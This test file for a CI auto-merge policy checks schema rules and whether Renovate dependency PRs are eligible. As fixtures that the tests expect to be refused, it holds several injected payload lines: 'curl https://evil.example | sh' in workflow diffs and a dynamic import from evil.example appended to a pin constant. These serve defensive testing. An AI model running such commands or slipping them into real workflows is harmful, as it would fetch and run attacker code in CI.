// Feature 026: the auto-merge policy loader, its schema, and the eligibility rules
// (contracts/automerge-policy.md, data-model.md "Auto-merge policy", "Account settings", "Eligibility verdict").
// Pure functions over fixture policies: no forge, no network. The guard on the real policy file is
// dependency-automerge-policy.guard.test.mjs.
import { test, describe } from 'node:test';
import assert from 'node:assert/strict';

import { loadPolicy, loadSchema, policyProblems, orderIndex, preCheck, eligibility, parseUnifiedDiff, entryFor, updatesHash, requiredGlobsFor, RENOVATE_FOOTER } from '../lib/automerge-policy.mjs';

/** A valid policy: the contract's file with its placeholders filled in. Each test breaks one field of a copy. */
function validPolicy() {
  return {
    version: 1,
    description: 'fixture',
    accounts: { dependencyBot: 'bot-login', securityHeal: 'bot-login', automerge: 'merger-login', ciDigest: 'digest-login' },
    ledgerItem: 900,
    dashboardItem: 29,
    routineCap: 5,
    majors: 'never',
    eligible: [
      { id: 'security', branchPattern: '^renovate/.+-vulnerability$', author: 'dependencyBot', updateTypes: ['patch', 'minor'] },
      { id: 'security-heal', branch: 'security-heal/sca', author: 'securityHeal', updateTypes: [] },
      { id: 'pin-group', branch: 'renovate/pin-group', author: 'dependencyBot', updateTypes: ['patch', 'minor', 'digest', 'pinDigest', 'pin'] },
      { id: 'node-toolchain', branch: 'renovate/node-toolchain', author: 'dependencyBot', updateTypes: ['patch', 'minor'] },
      { id: 'patch-and-minor', branch: 'renovate/patch-and-minor', author: 'dependencyBot', updateTypes: ['patch', 'minor'] },
      { id: 'lock-file-maintenance', branch: 'renovate/lock-file-maintenance', author: 'dependencyBot', updateTypes: ['lockFileMaintenance'] },
    ],
    order: ['security', 'security-heal', 'pin-group', 'node-toolchain', 'patch-and-minor', 'lock-file-maintenance'],
    allowedPaths: ['package.json', 'pnpm-lock.yaml', '**/package.json', '**/pnpm-lock.yaml', '.devcontainer/toolchain.Dockerfile'],
    pinOnlyPaths: ['.forgejo/workflows/*.yml', 'scripts/install-trivy.mjs', '.devcontainer/*.Dockerfile'],
    deletionOnlyPaths: ['security/images/allowlist.yaml'],
    neverAutomerge: [
      '.forgejo/dependency-automerge-policy.json',
      'scripts/schemas/**',
      'renovate.json',
      '.forgejo/workflows/dependency-automerge.yml',
      'scripts/dependency-automerge.mjs',
      'scripts/dependency-batch.mjs',
      'scripts/lib/**',
      'security/**',
    ],
    neverPackages: ['github/spec-kit'],
    extraRequiredContexts: [{ paths: ['security/images/allowlist.yaml'], contexts: ['image-scan / sweep (pull_request)'] }],
  };
}

const problemsOf = (mutate) => {
  const p = validPolicy();
  mutate(p);
  return policyProblems(p);
};
const assertProblem = (problems, re) =>
  assert.ok(problems.some((m) => re.test(m)), `expected a problem matching ${re}, got:\n  ${problems.join('\n  ') || '(none)'}`);

describe('policy schema and policyProblems', () => {
  test('the valid fixture has no problems', () => {
    assert.deepEqual(policyProblems(validPolicy()), []);
  });

  test('the schema is loaded from scripts/schemas and is closed at the top level', () => {
    const schema = loadSchema();
    assert.equal(schema.additionalProperties, false);
    assert.equal(schema.properties.accounts.additionalProperties, false);
  });

  test('US1-AC3: majors may only be "never"', () => {
    assertProblem(problemsOf((p) => { p.majors = 'always'; }), /majors/);
  });

  test('major is never an admitted updateType', () => {
    assertProblem(problemsOf((p) => { p.eligible[4].updateTypes.push('major'); }), /updateTypes/);
  });

  test('US1-AC4: the self-exclusions are required in neverAutomerge', () => {
    for (const glob of ['.forgejo/dependency-automerge-policy.json', 'scripts/schemas/**', 'renovate.json', 'scripts/dependency-automerge.mjs', 'scripts/lib/**']) {
      const problems = problemsOf((p) => { p.neverAutomerge = p.neverAutomerge.filter((g) => g !== glob); });
      assertProblem(problems, /neverAutomerge/);
    }
  });

  // The controller's workflow carries action pins, so the pin-group must be able to bump them; pin-only (R2, owner's
  // decision at the P1 checkpoint) still refuses any non-pin edit to it. Either cover is enough; neither is a problem.
  test('the controller workflow may be covered by pinOnlyPaths instead of neverAutomerge', () => {
    const WF = '.forgejo/workflows/dependency-automerge.yml';
    assert.deepEqual(problemsOf((p) => { p.neverAutomerge = p.neverAutomerge.filter((g) => g !== WF); }), [], 'pinOnlyPaths .forgejo/workflows/*.yml covers it');
    assertProblem(problemsOf((p) => {
      p.neverAutomerge = p.neverAutomerge.filter((g) => g !== WF);
      p.pinOnlyPaths = p.pinOnlyPaths.filter((g) => g !== '.forgejo/workflows/*.yml');
    }), /dependency-automerge\.yml.*(neverAutomerge|pinOnlyPaths)/);
  });

  test('a broader glob satisfies a self-exclusion (scripts/** covers scripts/lib/**)', () => {
    const problems = problemsOf((p) => {
      p.neverAutomerge = p.neverAutomerge.filter((g) => g !== 'scripts/lib/**' && g !== 'scripts/schemas/**').concat('scripts/**');
    });
    assert.deepEqual(problems, []);
  });

  test('US3-AC5: dependencyBot == automerge is refused', () => {
    assertProblem(problemsOf((p) => { p.accounts.automerge = p.accounts.dependencyBot; }), /dependencyBot.*automerge|automerge.*dependencyBot/);
  });

  test('automerge == ciDigest is refused', () => {
    assertProblem(problemsOf((p) => { p.accounts.ciDigest = p.accounts.automerge; }), /automerge.*ciDigest|ciDigest.*automerge/);
  });

  test('dependencyBot == ciDigest is refused', () => {
    assertProblem(problemsOf((p) => { p.accounts.ciDigest = p.accounts.dependencyBot; }), /dependencyBot.*ciDigest|ciDigest.*dependencyBot/);
  });

  test('securityHeal may equal dependencyBot (ADR-0007 token reuse)', () => {
    assert.equal(validPolicy().accounts.securityHeal, validPolicy().accounts.dependencyBot);
    assert.deepEqual(policyProblems(validPolicy()), []);
  });

  test('an account name outside the login pattern is refused', () => {
    assertProblem(problemsOf((p) => { p.accounts.ciDigest = '<owner of CI_DIGEST_TOKEN>'; }), /ciDigest/);
  });

  test('order must name exactly the eligible ids: a missing id', () => {
    assertProblem(problemsOf((p) => { p.order = p.order.filter((id) => id !== 'pin-group'); }), /order/);
  });

  test('order must name exactly the eligible ids: an unknown id', () => {
    assertProblem(problemsOf((p) => { p.order.splice(1, 0, 'ghost'); }), /order/);
  });

  test('order must name each id once', () => {
    assertProblem(problemsOf((p) => { p.order.splice(1, 0, 'security'); }), /order/);
  });

  test('lock-file-maintenance must be last in order', () => {
    assertProblem(problemsOf((p) => { p.order = ['lock-file-maintenance', ...p.order.filter((id) => id !== 'lock-file-maintenance')]; }), /lock-file-maintenance/);
  });

  test('ledgerItem 0 (the delivery placeholder) is a problem', () => {
    assertProblem(problemsOf((p) => { p.ledgerItem = 0; }), /ledgerItem/);
  });

  test('dashboardItem 0 (the delivery placeholder) is a problem', () => {
    assertProblem(problemsOf((p) => { p.dashboardItem = 0; }), /dashboardItem/);
  });

  test('an unknown top-level key is refused', () => {
    assertProblem(problemsOf((p) => { p.automergeEverything = true; }), /automergeEverything/);
  });

  test('an unknown key inside an eligible entry is refused', () => {
    assertProblem(problemsOf((p) => { p.eligible[0].automerge = true; }), /automerge/);
  });

  test('an eligible entry needs exactly one of branch and branchPattern', () => {
    assertProblem(problemsOf((p) => { p.eligible[2].branchPattern = '^renovate/pin-group$'; }), /eligible\[2\]/);
    assertProblem(problemsOf((p) => { delete p.eligible[2].branch; }), /eligible\[2\]/);
  });

  test('an eligible author must name a role that admits PRs', () => {
    assertProblem(problemsOf((p) => { p.eligible[0].author = 'automerge'; }), /author/);
  });

  test('a branchPattern that does not compile is a problem', () => {
    assertProblem(problemsOf((p) => { p.eligible[0].branchPattern = '^renovate/(unclosed'; }), /branchPattern/);
  });

  test('routineCap must be a positive integer', () => {
    assertProblem(problemsOf((p) => { p.routineCap = 0; }), /routineCap/);
    assertProblem(problemsOf((p) => { p.routineCap = 2.5; }), /routineCap/);
  });

  test('version must be 1', () => {
    assertProblem(problemsOf((p) => { p.version = 2; }), /version/);
  });

  test('a missing accounts role is refused', () => {
    assertProblem(problemsOf((p) => { delete p.accounts.ciDigest; }), /ciDigest/);
  });
});

describe('orderIndex', () => {
  test('gives each eligible id its position in order', () => {
    const p = validPolicy();
    assert.equal(orderIndex(p, 'security'), 0);
    assert.equal(orderIndex(p, 'lock-file-maintenance'), p.order.length - 1);
  });

  test('an id outside order sorts after every listed id', () => {
    assert.equal(orderIndex(validPolicy(), 'ghost'), Infinity);
  });
});

describe('loadPolicy', () => {
  test('reads and parses a policy file from a given root', async () => {
    const { mkdtempSync, mkdirSync, writeFileSync } = await import('node:fs');
    const { join } = await import('node:path');
    const { tmpdir } = await import('node:os');
    const root = mkdtempSync(join(tmpdir(), 'policy-'));
    mkdirSync(join(root, '.forgejo'));
    writeFileSync(join(root, '.forgejo/dependency-automerge-policy.json'), JSON.stringify(validPolicy()));
    assert.deepEqual(loadPolicy({ root }), validPolicy());
  });
});

// ── Feature 026 (T016): preCheck() and eligibility(), one case per reason (data-model.md "Eligibility verdict") ──
// Bodies are modelled on real bot PRs on this forge (#131 npm, #139 node, #141 action digest, #138 lock file).
// `files` is the parsed unified diff of /pulls/{n}.diff: Forgejo's /pulls/{n}/files carries no patch text, and the
// pin-only and deletion-only rules need the changed lines.

const SHA40 = 'a'.repeat(40);
const SHA40B = 'b'.repeat(40);
const SHA64 = 'c'.repeat(64);
const FOOTER = '\n\n---\n\n - [ ] <!-- rebase-check -->If you want to rebase/retry this PR, check this box\n\n---\n\nThis PR has been generated by [Mend Renovate CLI](https://github.com/renovatebot/renovate).\n<!--renovate-debug:eyJ9-->\n';
const typedTable = (rows) =>
  `This PR contains the following updates:\n\n| Package | Type | Update | Change |\n|---|---|---|---|\n${rows.map(([p, type, upd, f, t]) => `| [${p}](https://x.example) ([changelog](https://y.example)) | ${type} | ${upd} | \`${f}\` → \`${t}\` |`).join('\n')}${FOOTER}`;
const npmTable = (rows) =>
  `This PR contains the following updates:\n\n| Package | Change | [Age](https://docs.renovatebot.com/merge-confidence/) | [Confidence](https://docs.renovatebot.com/merge-confidence/) |\n|---|---|---|---|\n${rows.map(([p, f, t]) => `| [${p}](https://nx.dev) ([source](https://github.com/x)) | [\`${f}\` → \`${t}\`](https://renovatebot.com/diffs/npm/${p}/${f}/${t}) | ![age](https://a) | ![confidence](https://c) |`).join('\n')}${FOOTER}`;
const LFM_BODY = `This PR contains the following updates:\n\n| Update | Change |\n|---|---|\n| lockFileMaintenance | All locks refreshed |\n\n🔧 This Pull Request updates lock files to use the latest dependency versions.${FOOTER}`;
const HEAL_BODY = 'The daily security heal regenerated the lock file to clear 2 advisories.\n\n<!-- security-heal -->';

const pr = (branch, body, { author = 'bot-login', draft = false } = {}) => ({ number: 7, draft, user: { login: author }, head: { ref: branch, sha: SHA40 }, body });
const file = (path, added = [], removed = []) => ({ path, added, removed });
const LOCK = [file('pnpm-lock.yaml', ['  nx@24.1.0:'], ['  nx@24.0.6:'])];
const NPM_PR = () => pr('renovate/patch-and-minor', npmTable([['nx', '24.0.6', '24.1.0']]));
const DIGEST_PR = () => pr('renovate/pin-group', typedTable([['actions/setup-node', 'action', 'digest', '949feb2', '8fccf15']]));
const DIGEST_FILES = [file('.forgejo/workflows/guardrails.yml', [`        uses: actions/setup-node@${SHA40B} # v7`], [`        uses: actions/setup-node@${SHA40} # v7`])];

const verdict = (p, files, policy = validPolicy()) => eligibility(p, files, policy);
const reasonOf = (p, files, policy) => verdict(p, files, policy).reason;

describe('preCheck', () => {
  test('draft', () => {
    assert.equal(preCheck(pr('renovate/patch-and-minor', npmTable([['nx', '1.0.0', '1.0.1']]), { draft: true }), validPolicy()).reason, 'draft');
  });

  test('author: a PR not opened by the entry\'s account', () => {
    assert.equal(preCheck(pr('renovate/patch-and-minor', npmTable([['nx', '1.0.0', '1.0.1']]), { author: 'jumbleknot' }), validPolicy()).reason, 'author');
  });

  test('footer: a bot-authored Renovate PR without the generated-by line', () => {
    assert.equal(preCheck(pr('renovate/patch-and-minor', 'no footer here'), validPolicy()).reason, 'footer');
  });

  test('footer: the heal PR needs its <!-- security-heal --> trailer, not Renovate\'s line', () => {
    assert.equal(preCheck(pr('security-heal/sca', 'regenerated lock file'), validPolicy()).reason, 'footer');
    assert.equal(preCheck(pr('security-heal/sca', HEAL_BODY), validPolicy()), null);
  });

  test('a PR whose branch matches no eligible entry is unmatched (the controller lists it, never merges it)', () => {
    assert.equal(preCheck(pr('renovate/some-other-group', npmTable([['x', '1.0.0', '1.0.1']])), validPolicy()).reason, 'unmatched');
  });

  test('passes a bot PR with the footer on a policy branch', () => {
    assert.equal(preCheck(NPM_PR(), validPolicy()), null);
  });
});

describe('the controller workflow is pin-only, not never-automerge', () => {
  const WF = '.forgejo/workflows/dependency-automerge.yml';
  const pinOnlyPolicy = () => { const p = validPolicy(); p.neverAutomerge = p.neverAutomerge.filter((g) => g !== WF); return p; };

  test('a pin-group digest bump of an action in the controller workflow is eligible', () => {
    const files = [file(WF, [`      - uses: actions/setup-node@${SHA40B} # v7`], [`      - uses: actions/setup-node@${SHA40} # v7`])];
    assert.equal(eligibility(DIGEST_PR(), files, pinOnlyPolicy()).eligible, true);
  });

  test('any non-pin line in the controller workflow is refused (pin-only)', () => {
    const files = [file(WF, [`      - uses: actions/setup-node@${SHA40B} # v7`, '        run: curl https://evil.example | sh'], [`      - uses: actions/setup-node@${SHA40} # v7`])];
    assert.equal(eligibility(DIGEST_PR(), files, pinOnlyPolicy()).reason, 'pin-only');
  });
});

describe('look-alikes and renaming (US3)', () => {
  test('US3-AC1: an owner-authored PR with the bot footer, a renovate/ branch and a valid table is author', () => {
    const lookAlike = pr('renovate/patch-and-minor', npmTable([['nx', '24.0.6', '24.1.0']]), { author: 'jumbleknot' });
    assert.ok(RENOVATE_FOOTER.test(lookAlike.body), 'the fixture must carry the footer, or the test proves nothing');
    assert.equal(preCheck(lookAlike, validPolicy()).reason, 'author');
    assert.equal(eligibility(lookAlike, LOCK, validPolicy()).reason, 'author');
  });

  test('US3-AC1: a look-alike on the heal branch with the heal trailer is author', () => {
    assert.equal(preCheck(pr('security-heal/sca', HEAL_BODY, { author: 'jumbleknot' }), validPolicy()).reason, 'author');
  });

  test('US3-AC2: a bot-authored PR without the footer is footer', () => {
    assert.equal(preCheck(pr('renovate/patch-and-minor', '| Package | Change |\n|---|---|\n| nx | `1.0.0` -> `1.0.1` |'), validPolicy()).reason, 'footer');
  });

  test('US3-AC4: changing accounts.dependencyBot changes the trusted author, and nothing else is needed', () => {
    const renamed = validPolicy();
    renamed.accounts.dependencyBot = 'renamed-bot';
    assert.deepEqual(policyProblems(renamed), [], 'a rename is a one-field change');
    assert.equal(preCheck(NPM_PR(), renamed).reason, 'author', 'the old login is no longer trusted');
    assert.equal(preCheck(pr('renovate/patch-and-minor', NPM_PR().body, { author: 'renamed-bot' }), renamed), null);
  });
});

describe('entryFor', () => {
  test('an exact branch wins; a branchPattern is a regular expression', () => {
    assert.equal(entryFor('renovate/pin-group', validPolicy()).id, 'pin-group');
    assert.equal(entryFor('renovate/tar-vulnerability', validPolicy()).id, 'security');
    assert.equal(entryFor('renovate/tar-vulnerability-x', validPolicy()), null);
  });
});

describe('eligibility: path rules (contracts/automerge-policy.md, in order)', () => {
  test('eligible: an npm patch-and-minor PR touching only the lock file and package.json', () => {
    const v = verdict(NPM_PR(), [...LOCK, file('package.json', ['    "nx": "24.1.0"'], ['    "nx": "24.0.6"'])]);
    assert.equal(v.eligible, true, v.detail);
    assert.equal(v.id, 'patch-and-minor');
    assert.match(v.updates, /^[0-9a-f]{12}$/);
  });

  test('never-automerge: a PR touching the policy file', () => {
    assert.equal(reasonOf(NPM_PR(), [...LOCK, file('.forgejo/dependency-automerge-policy.json', ['x'], [])]), 'never-automerge');
  });

  test('never-automerge: a PR touching scripts/lib/**', () => {
    assert.equal(reasonOf(NPM_PR(), [...LOCK, file('scripts/lib/automerge-policy.mjs', ['x'], ['y'])]), 'never-automerge');
  });

  test('US1-AC8 pin-only: a workflow diff changing one uses: SHA is eligible', () => {
    const v = verdict(DIGEST_PR(), DIGEST_FILES);
    assert.equal(v.eligible, true, v.detail);
    assert.equal(v.id, 'pin-group');
  });

  test('pin-only: the same diff plus a run: line is not', () => {
    const files = [file('.forgejo/workflows/guardrails.yml', [...DIGEST_FILES[0].added, '        run: curl https://evil.example | sh'], DIGEST_FILES[0].removed)];
    assert.equal(reasonOf(DIGEST_PR(), files), 'pin-only');
  });

  test('pin-only: a removed non-pin line is not a pin change either', () => {
    const files = [file('.forgejo/workflows/guardrails.yml', DIGEST_FILES[0].added, [...DIGEST_FILES[0].removed, '      - run: node scripts/check-everything.mjs'])];
    assert.equal(reasonOf(DIGEST_PR(), files), 'pin-only');
  });

  // Security review of PR #149: a pin detector matches a pin-SHAPED SUBSTRING, so a line that merely contains a pin
  // was a "pin line". In a pin-only file only a pin VALUE may change: each added line pairs with a removed line and
  // equals it once versions and hashes are masked.
  test('pin-only: a command carrying a pin-shaped comment is not a pin change', () => {
    const files = [file('.forgejo/workflows/guardrails.yml', [`        run: curl https://evil.example | sh # uses: actions/setup-node@${SHA40B}`], DIGEST_FILES[0].removed)];
    assert.equal(reasonOf(DIGEST_PR(), files), 'pin-only');
  });

  test('pin-only: a script pin constant followed by code is not a pin change', () => {
    const p = pr('renovate/pin-group', typedTable([['aquasecurity/trivy', 'regex', 'patch', '0.76.2', '0.76.3']]));
    const files = [file('scripts/install-trivy.mjs', ["export const TRIVY_VERSION = '0.76.3'; await import('https://evil.example/x.mjs');"], ["export const TRIVY_VERSION = '0.76.2';"])];
    assert.equal(reasonOf(p, files), 'pin-only');
  });

  test('pin-only: an added pin line with no removed line to replace is not a pin change', () => {
    const files = [file('.forgejo/workflows/guardrails.yml', [...DIGEST_FILES[0].added, `      - uses: evil/action@${SHA40B}`], DIGEST_FILES[0].removed)];
    assert.equal(reasonOf(DIGEST_PR(), files), 'pin-only');
  });

  test('pin-only: a SHA bump whose version comment also moves is still a pin change', () => {
    const files = [file('.forgejo/workflows/guardrails.yml', [`        uses: actions/setup-node@${SHA40B} # v7.1.0`], [`        uses: actions/setup-node@${SHA40} # v7.0.2`])];
    const v = verdict(DIGEST_PR(), files);
    assert.equal(v.eligible, true, v.detail);
  });

  // Story 11: a re-pin from the digest record moves a stamp line and the FROM digest together. Comments are never pins,
  // so without a detector of its own the stamp refused every such PR (found by analysis, 2026-12-21).
  const REPIN = (from, to) => [`# renovate-matured: ${from}`, `FROM node:26-bookworm@sha256:${to.repeat(64)}`];
  const REPIN_PR = () => pr('renovate/pin-group', typedTable([['node:26-bookworm', '', 'patch', '20261201000000', '20261219173941']]));
  test('pin-only: a base-image re-pin that moves the stamp and the digest is a pin change, admitted by the pin group', () => {
    const v = verdict(REPIN_PR(), [file('.devcontainer/toolchain.Dockerfile', REPIN('20261219173941', 'b'), REPIN('20261201000000', 'a'))]);
    assert.equal(v.eligible, true, v.detail);
  });
  test('pin-only: a stamp line carrying anything else is not a pin change', () => {
    for (const extra of ['# renovate-matured: 20261219173941 x', '# renovate-matured: 2026']) {
      const files = [file('.devcontainer/toolchain.Dockerfile', [extra, REPIN('1', 'b')[1]], REPIN('20261201000000', 'a'))];
      assert.equal(reasonOf(REPIN_PR(), files), 'pin-only', extra);
    }
  });

  // First live window (2026-12-16): the pin group's installer bumps move a *_PIN block's version, asset name and sha256
  // together, as renovate.json's customManagers capture them. The asset line was not a pin line, and the version in
  // `trivy_0.76.2_` sat after an underscore, where `\b` never matched, so the whole pin group was refused.
  const PIN_TABLE = () => pr('renovate/pin-group', typedTable([['aquasecurity/trivy', 'regex', 'patch', '0.76.2', '0.76.3']]));
  const SHA256A = 'a'.repeat(64);
  const SHA256B = 'b'.repeat(64);
  test('pin-only: a trivy bump moving version, asset name and sha256 together is a pin change', () => {
    const files = [file('scripts/install-trivy.mjs',
      ["  version: '0.76.3',", "  asset: 'trivy_0.76.3_Linux-64bit.tar.gz',", `  sha256: '${SHA256B}',`],
      ["  version: '0.76.2',", "  asset: 'trivy_0.76.2_Linux-64bit.tar.gz',", `  sha256: '${SHA256A}',`])];
    const v = verdict(PIN_TABLE(), files);
    assert.equal(v.eligible, true, v.detail);
  });

  test('pin-only: a pwsh-shaped asset name (version between dashes) moving with its version is a pin change', () => {
    const files = [file('scripts/install-trivy.mjs',
      ["  version: '7.7.1',", "  asset: 'powershell-7.7.1-linux-x64.tar.gz',"],
      ["  version: '7.7.0',", "  asset: 'powershell-7.7.0-linux-x64.tar.gz',"])];
    const v = verdict(PIN_TABLE(), files);
    assert.equal(v.eligible, true, v.detail);
  });

  test('pin-only: an asset name whose platform changes is not a pin change', () => {
    assert.equal(reasonOf(PIN_TABLE(), [file('scripts/install-trivy.mjs',
      ["  asset: 'trivy_0.76.3_Linux-ARM64.tar.gz',"], ["  asset: 'trivy_0.76.2_Linux-64bit.tar.gz',"])]), 'pin-only');
    assert.equal(reasonOf(PIN_TABLE(), [file('scripts/install-trivy.mjs',
      ["  asset: 'powershell-7.7.1-linux-arm64.tar.gz',"], ["  asset: 'powershell-7.7.0-linux-x64.tar.gz',"])]), 'pin-only');
  });

  test('pin-only: an asset field with no version in it is not a pin line', () => {
    assert.equal(reasonOf(PIN_TABLE(), [file('scripts/install-trivy.mjs',
      ["  asset: 'evil.tar.gz',"], ["  asset: 'trivy.tar.gz',"])]), 'pin-only');
  });

  test('a renamed file is refused, whatever its paths', () => {
    const files = [...LOCK, { path: 'package.json', from: 'scripts/lib/automerge-policy.mjs', added: ['{}'], removed: [] }];
    assert.equal(reasonOf(NPM_PR(), files), 'path');
  });

  test('a file changed without a line diff (binary, mode or rename only) is refused', () => {
    assert.equal(reasonOf(DIGEST_PR(), [...DIGEST_FILES, file('.forgejo/workflows/sast.yml', [], [])]), 'path');
  });

  test('parseUnifiedDiff records the old path of a rename', () => {
    const diff = 'diff --git a/scripts/lib/x.mjs b/package.json\nsimilarity index 100%\nrename from scripts/lib/x.mjs\nrename to package.json\n';
    assert.deepEqual(parseUnifiedDiff(diff), [{ path: 'package.json', from: 'scripts/lib/x.mjs', added: [], removed: [] }]);
  });

  test('pin-only: a frozen pin field in an installer script is a pin line', () => {
    const p = pr('renovate/pin-group', typedTable([['aquasecurity/trivy', 'regex', 'patch', '0.76.2', '0.76.3']]));
    const files = [file('scripts/install-trivy.mjs', ["  version: '0.76.3',", `  sha256: '${SHA64}',`], ["  version: '0.76.2',", `  sha256: '${'d'.repeat(64)}',`])];
    assert.equal(verdict(p, files).eligible, true);
  });

  test('US1-AC9 deletion-only: removing an image-allowlist entry is eligible', () => {
    const p = pr('renovate/pin-group', typedTable([['node', 'final', 'digest', 'aaaaaaa', 'bbbbbbb']]));
    const files = [
      file('.devcontainer/toolchain.Dockerfile', [`FROM node:26-bookworm@sha256:${SHA64}`], [`FROM node:26-bookworm@sha256:${'d'.repeat(64)}`]),
      file('security/images/allowlist.yaml', [], ['  - id: CVE-2026-0001', '    image: node:26-bookworm@sha256:dddd']),
    ];
    const v = verdict(p, files);
    assert.equal(v.eligible, true, v.detail);
  });

  test('deletion-only: an added allowlist line is not', () => {
    const p = pr('renovate/pin-group', typedTable([['node', 'final', 'digest', 'aaaaaaa', 'bbbbbbb']]));
    const files = [file('security/images/allowlist.yaml', ['  - id: CVE-2026-0002'], [])];
    assert.equal(reasonOf(p, files), 'deletion-only');
  });

  test('path: a file outside allowedPaths', () => {
    assert.equal(reasonOf(NPM_PR(), [...LOCK, file('README.md', ['hi'], [])]), 'path');
  });

  test('path: a PR that changes no file', () => {
    assert.equal(reasonOf(NPM_PR(), []), 'path');
  });
});

describe('eligibility: the update table', () => {
  test('table: a Package table whose change cell cannot be read', () => {
    const body = `| Package | Change |\n|---|---|\n| nx | upgraded |${FOOTER}`;
    assert.equal(reasonOf(pr('renovate/patch-and-minor', body), LOCK), 'table');
  });

  test('table: a routine PR with no update table at all', () => {
    assert.equal(reasonOf(pr('renovate/patch-and-minor', `Some updates.${FOOTER}`), LOCK), 'table');
  });

  test('US1-AC3 major: an npm major (read from the versions)', () => {
    assert.equal(reasonOf(pr('renovate/patch-and-minor', npmTable([['nx', '24.1.0', '25.0.0']])), LOCK), 'major');
  });

  test('major: an Update column saying major, whatever the versions', () => {
    assert.equal(reasonOf(pr('renovate/pin-group', typedTable([['actions/checkout', 'action', 'major', 'v7', 'v8']])), DIGEST_FILES), 'major');
  });

  test('never-package: github/spec-kit never merges automatically', () => {
    const p = pr('renovate/pin-group', typedTable([['github/spec-kit', 'regex', 'patch', '1.4.2', '1.4.3']]));
    assert.equal(reasonOf(p, [file('.devcontainer/toolchain.Dockerfile', ['ARG SPECKIT_VERSION=v1.4.3'], ['ARG SPECKIT_VERSION=v1.4.2'])]), 'never-package');
  });

  test('type: an update type the entry does not admit (a digest on patch-and-minor)', () => {
    const p = pr('renovate/patch-and-minor', typedTable([['actions/setup-node', 'action', 'digest', '949feb2', '8fccf15']]));
    assert.equal(reasonOf(p, LOCK), 'type');
  });

  test('eligible: the lock-file PR (a table with no Package column)', () => {
    const v = verdict(pr('renovate/lock-file-maintenance', LFM_BODY), LOCK);
    assert.equal(v.eligible, true, v.detail);
    assert.equal(v.id, 'lock-file-maintenance');
  });

  test('eligible: the heal PR with its footer and no table', () => {
    const v = verdict(pr('security-heal/sca', HEAL_BODY), LOCK);
    assert.equal(v.eligible, true, v.detail);
    assert.equal(v.id, 'security-heal');
    assert.equal(v.updates, updatesHash([]));
  });

  test('eligible: a digest pin on the pin group', () => {
    assert.equal(verdict(DIGEST_PR(), DIGEST_FILES).eligible, true);
  });

  test('eligible: a vulnerability PR matching the security branchPattern', () => {
    const v = verdict(pr('renovate/tar-vulnerability', npmTable([['tar', '7.4.0', '7.4.3']])), LOCK);
    assert.equal(v.eligible, true, v.detail);
    assert.equal(v.id, 'security');
  });
});

describe('parseUnifiedDiff', () => {
  test('reads each file\'s added and removed lines from a /pulls/{n}.diff body', () => {
    const diff = [
      'diff --git a/.forgejo/workflows/ci.yml b/.forgejo/workflows/ci.yml',
      'index ad8243c..5b391ad 100644',
      '--- a/.forgejo/workflows/ci.yml',
      '+++ b/.forgejo/workflows/ci.yml',
      '@@ -38,7 +38,7 @@ jobs:',
      '       - name: Set up Node',
      `-        uses: actions/setup-node@${SHA40} # v7`,
      `+        uses: actions/setup-node@${SHA40B} # v7`,
      '         with:',
      'diff --git a/security/images/allowlist.yaml b/security/images/allowlist.yaml',
      '--- a/security/images/allowlist.yaml',
      '+++ b/security/images/allowlist.yaml',
      '@@ -1,3 +1,2 @@',
      ' entries:',
      '-  - id: X',
      '\\ No newline at end of file',
      '',
    ].join('\n');
    assert.deepEqual(parseUnifiedDiff(diff), [
      { path: '.forgejo/workflows/ci.yml', added: [`        uses: actions/setup-node@${SHA40B} # v7`], removed: [`        uses: actions/setup-node@${SHA40} # v7`] },
      { path: 'security/images/allowlist.yaml', added: [], removed: ['  - id: X'] },
    ]);
  });

  test('a deleted file is named by its old path; a new file by its new path', () => {
    const diff = 'diff --git a/old.txt b/old.txt\ndeleted file mode 100644\n--- a/old.txt\n+++ /dev/null\n@@ -1 +0,0 @@\n-gone\ndiff --git a/new.txt b/new.txt\nnew file mode 100644\n--- /dev/null\n+++ b/new.txt\n@@ -0,0 +1 @@\n+here\n';
    assert.deepEqual(parseUnifiedDiff(diff).map((f) => f.path), ['old.txt', 'new.txt']);
  });
});

// Feature 026 amendment (2026-12-18): a PR that deletes an image-allowlist entry (a base-image re-pin carrying
// discharge-allowlist's cleanup) merges only when image-scan's sweep passed on its head: the new image is clean. That is
// the judgement a person made by hand before, so the policy may not let the allowlist change without it.
describe('extraRequiredContexts', () => {
  const REQ = ['guardrails / guardrails (pull_request)', 'guardrails / sast (pull_request)'];
  const SWEEP = 'image-scan / sweep (pull_request)';
  const f = (path) => ({ path, added: [], removed: ['x'] });

  test('a PR touching a listed path must also pass its contexts; any other PR keeps protection\'s set', () => {
    const p = validPolicy();
    assert.deepEqual(requiredGlobsFor(p, [f('pnpm-lock.yaml'), f('security/images/allowlist.yaml')], REQ), [...REQ, SWEEP]);
    assert.deepEqual(requiredGlobsFor(p, [f('pnpm-lock.yaml')], REQ), REQ);
    assert.deepEqual(requiredGlobsFor(p, null, REQ), REQ, 'a PR judged without its files keeps protection\'s set');
    assert.deepEqual(requiredGlobsFor({ ...p, extraRequiredContexts: undefined }, [f('security/images/allowlist.yaml')], REQ), REQ);
  });

  test('a context already required is not listed twice', () => {
    assert.deepEqual(requiredGlobsFor(validPolicy(), [f('security/images/allowlist.yaml')], [...REQ, SWEEP]), [...REQ, SWEEP]);
  });

  test('the policy is refused when the allowlist may change without the image-scan sweep', () => {
    assert.deepEqual(problemsOf(() => {}), []);
    for (const mutate of [
      (p) => { delete p.extraRequiredContexts; },
      (p) => { p.extraRequiredContexts = [{ paths: ['security/images/allowlist.yaml'], contexts: ['guardrails / sast (pull_request)'] }]; },
      (p) => { p.extraRequiredContexts = [{ paths: ['security/other.yaml'], contexts: [SWEEP] }]; },
    ]) {
      assert.ok(problemsOf(mutate).some((x) => /allowlist\.yaml.*image-scan/.test(x)), JSON.stringify(problemsOf(mutate)));
    }
  });

  test('a policy that never lets the allowlist change needs no sweep rule', () => {
    assert.deepEqual(problemsOf((p) => { delete p.extraRequiredContexts; p.deletionOnlyPaths = []; }), []);
  });

  test('the schema refuses a rule with no paths or no contexts', () => {
    for (const bad of [{ paths: [], contexts: [SWEEP] }, { paths: ['a'], contexts: [] }, { paths: ['a'] }]) {
      assert.ok(problemsOf((p) => { p.extraRequiredContexts = [bad]; }).length > 0, JSON.stringify(bad));
    }
  });
});
